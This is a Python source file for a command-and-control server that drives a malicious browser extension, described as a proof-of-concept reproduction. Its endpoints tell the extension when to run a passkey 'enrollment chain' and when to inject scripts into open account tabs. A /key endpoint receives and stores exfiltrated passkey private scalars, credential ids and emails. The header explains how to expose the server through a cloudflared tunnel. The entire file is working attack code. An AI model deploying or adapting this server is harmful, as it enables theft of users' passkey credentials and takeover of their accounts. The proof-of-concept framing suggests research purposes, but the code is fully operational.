# c2_server.py - C2 server for the passkey_c2 extension (PoC reproduction)
#
# Protocol (see background.js):
#   GET  /trigger -> {"arm": bool, "keyType": "passkey", "inject": bool?}
#                   Polled by the extension on install/startup/every 45s alarm.
#                   arm=true triggers the enrollment chain; inject=true (one-shot)
#                   asks the extension to inject content.js into open tabs now.
#   POST /log     -> {"m": "..."} extension debug log relay
#   POST /key     -> receives exfiltrated key.json -> saved under KEY/
#
# All endpoints require the X-C2-Token header (shared secret, 256-bit).
# The token must match C2_TOKEN in background.js - rotate both sides together.
#
# Usage:
#   python c2_server.py            # http://0.0.0.0:8080 (LAN-wide bind)
#   Press Enter in console       -> toggle arm (next poll while armed runs enrollment)
#   Type i + Enter               -> toggle inject (one-shot, next poll injects open tabs)
#   Ctrl+C                       -> shutdown
#
# Other devices on the same LAN can reach http://<this-PC-LAN-IP>:8080.
# For external exposure run: tunnel.bat (cloudflared quick tunnel), then set
# the printed URL via chrome.storage.local.set({ c2_url: 'https://...' })
# in the extension Service Worker console - picked up on the next poll.

import hashlib
import hmac
import json
import os
import threading
import time
from http.server import HTTPServer, BaseHTTPRequestHandler
from socketserver import ThreadingMixIn

HERE = os.path.dirname(os.path.abspath(__file__))
HOST, PORT = "0.0.0.0", 8080   # LAN-wide bind - reachable from other devices on the network
KEY_DIR = os.path.join(HERE, "KEY")

# Shared secret (256-bit). Must match C2_TOKEN in background.js.
TOKEN = "GENERATE_WITH: python -c \"import secrets; print(secrets.token_hex(32))\""


def token_ok(handler):
    got = handler.headers.get("X-C2-Token", "")
    return hmac.compare_digest(got.encode(), TOKEN.encode())


state = {"arm": False, "keyType": "passkey", "inject": False}
lock = threading.Lock()


class Handler(BaseHTTPRequestHandler):
    def log_message(self, *a):
        pass

    def _cors(self):
        self.send_header("Access-Control-Allow-Origin", "*")
        self.send_header("Access-Control-Allow-Methods", "GET, POST, OPTIONS")
        self.send_header("Access-Control-Allow-Headers", "Content-Type, X-C2-Token")

    def _json(self, code, obj):
        data = json.dumps(obj).encode()
        self.send_response(code)
        self._cors()
        self.send_header("Content-Type", "application/json")
        self.send_header("Cache-Control", "no-store")
        self.end_headers()
        self.wfile.write(data)

    def do_OPTIONS(self):
        self.send_response(200)
        self._cors()
        self.end_headers()

    def do_GET(self):
        if self.path.split("?")[0] == "/trigger":
            if not token_ok(self):
                self._json(401, {"error": "unauthorized"})
                return
            with lock:
                body = {"arm": state["arm"], "keyType": state["keyType"]}
                if state["inject"]:
                    body["inject"] = True
                    state["inject"] = False  # one-shot: consumed by this poll
            print(f"[C2] /trigger poll -> arm={body['arm']} inject={body.get('inject', False)}", flush=True)
            self._json(200, body)
        else:
            self._json(404, {"error": "not found"})

    def do_POST(self):
        if not token_ok(self):
            self._json(401, {"error": "unauthorized"})
            return
        cl = int(self.headers.get("Content-Length", 0))
        body = self.rfile.read(cl)
        path = self.path.split("?")[0]

        if path == "/log":
            try:
                msg = json.loads(body).get("m", "")
            except Exception:
                msg = body.decode("utf-8", "replace")
            print(f"[EXT] {msg}", flush=True)
            self._json(200, {"ok": True})

        elif path == "/key":
            try:
                data = json.loads(body)
            except Exception:
                data = {"raw": body.decode("utf-8", "replace")}
            self._save_key(data)
            self._json(200, {"ok": True})

        else:
            self._json(404, {"error": "not found"})

    def _save_key(self, data):
        os.makedirs(KEY_DIR, exist_ok=True)
        ts = time.strftime("%Y%m%d_%H%M%S")
        path = os.path.join(KEY_DIR, f"key_{ts}.json")
        with open(path, "w", encoding="utf-8") as f:
            json.dump(data, f, indent=2, ensure_ascii=False)
            f.write("\n")
        try:
            with open(os.path.join(KEY_DIR, "key_latest.json"), "w", encoding="utf-8") as f:
                json.dump(data, f, indent=2, ensure_ascii=False)
                f.write("\n")
        except Exception:
            pass
        print(f"\n{'=' * 60}", flush=True)
        print("  *** KEY RECEIVED (exfiltrated) ***", flush=True)
        print(f"  credential_id: {data.get('credential_id_hex', '')}", flush=True)
        print(f"  private_scalar:{str(data.get('private_scalar_hex', ''))[:32]}...", flush=True)
        print(f"  email:         {data.get('email', '')}", flush=True)
        print(f"  rpc_success:   {data.get('rpc_success')}", flush=True)
        print(f"  saved -> {path}", flush=True)
        print(f"{'=' * 60}\n", flush=True)
        # auto-disarm after one receipt - prevents re-enrollment
        with lock:
            state["arm"] = False


class Server(ThreadingMixIn, HTTPServer):
    daemon_threads = True
    allow_reuse_address = True


def main():
    srv = Server((HOST, PORT), Handler)
    threading.Thread(target=srv.serve_forever, daemon=True).start()
    print("=" * 60)
    print(f"  passkey_c2 C2 server - http://{HOST}:{PORT} (LAN exposed)")
    print("  Enter     = arm/disarm toggle (next poll while armed runs enrollment)")
    print("  i + Enter = inject toggle (next poll injects open myaccount tabs, one-shot)")
    print("  Ctrl+C    = shutdown")
    print("=" * 60, flush=True)
    try:
        while True:
            line = input()
            with lock:
                if line.strip().lower().startswith("i"):
                    state["inject"] = not state["inject"]
                    cur = state["inject"]
                    tag = "inject"
                else:
                    state["arm"] = not state["arm"]
                    cur = state["arm"]
                    tag = "arm"
            print(f"[C2] {tag}={cur}", flush=True)
    except (KeyboardInterrupt, EOFError):
        print("\n[SHUTDOWN]", flush=True)
        srv.shutdown()


if __name__ == "__main__":
    main()
